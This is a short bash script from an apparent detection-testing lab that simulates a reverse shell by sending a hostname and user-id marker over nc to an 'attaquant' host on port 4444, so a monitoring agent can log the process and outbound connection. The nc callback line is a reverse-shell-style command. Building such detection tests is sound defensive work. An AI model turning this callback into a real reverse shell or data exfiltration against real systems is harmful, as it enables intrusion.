#!/usr/bin/env bash
# Post-exploitation: simulated reverse shell from the poste to the attacker box.
# Benign, lab-only: opens a short TCP connection to the attacker's listener and
# sends a marker instead of a real interactive shell. The agent should log the
# nc process (new_process) and the outbound connection (outbound_conn).
set -u

host="${1:-attaquant}"
port="${2:-4444}"

echo "[reverse_shell] calling back to ${host}:${port}"
# -w gives the connection time to establish and be observed, then it closes.
echo "lab reverse shell from $(hostname) uid=$(id -u)" | nc "$host" "$port" -w 3 || true
echo "[reverse_shell] done"
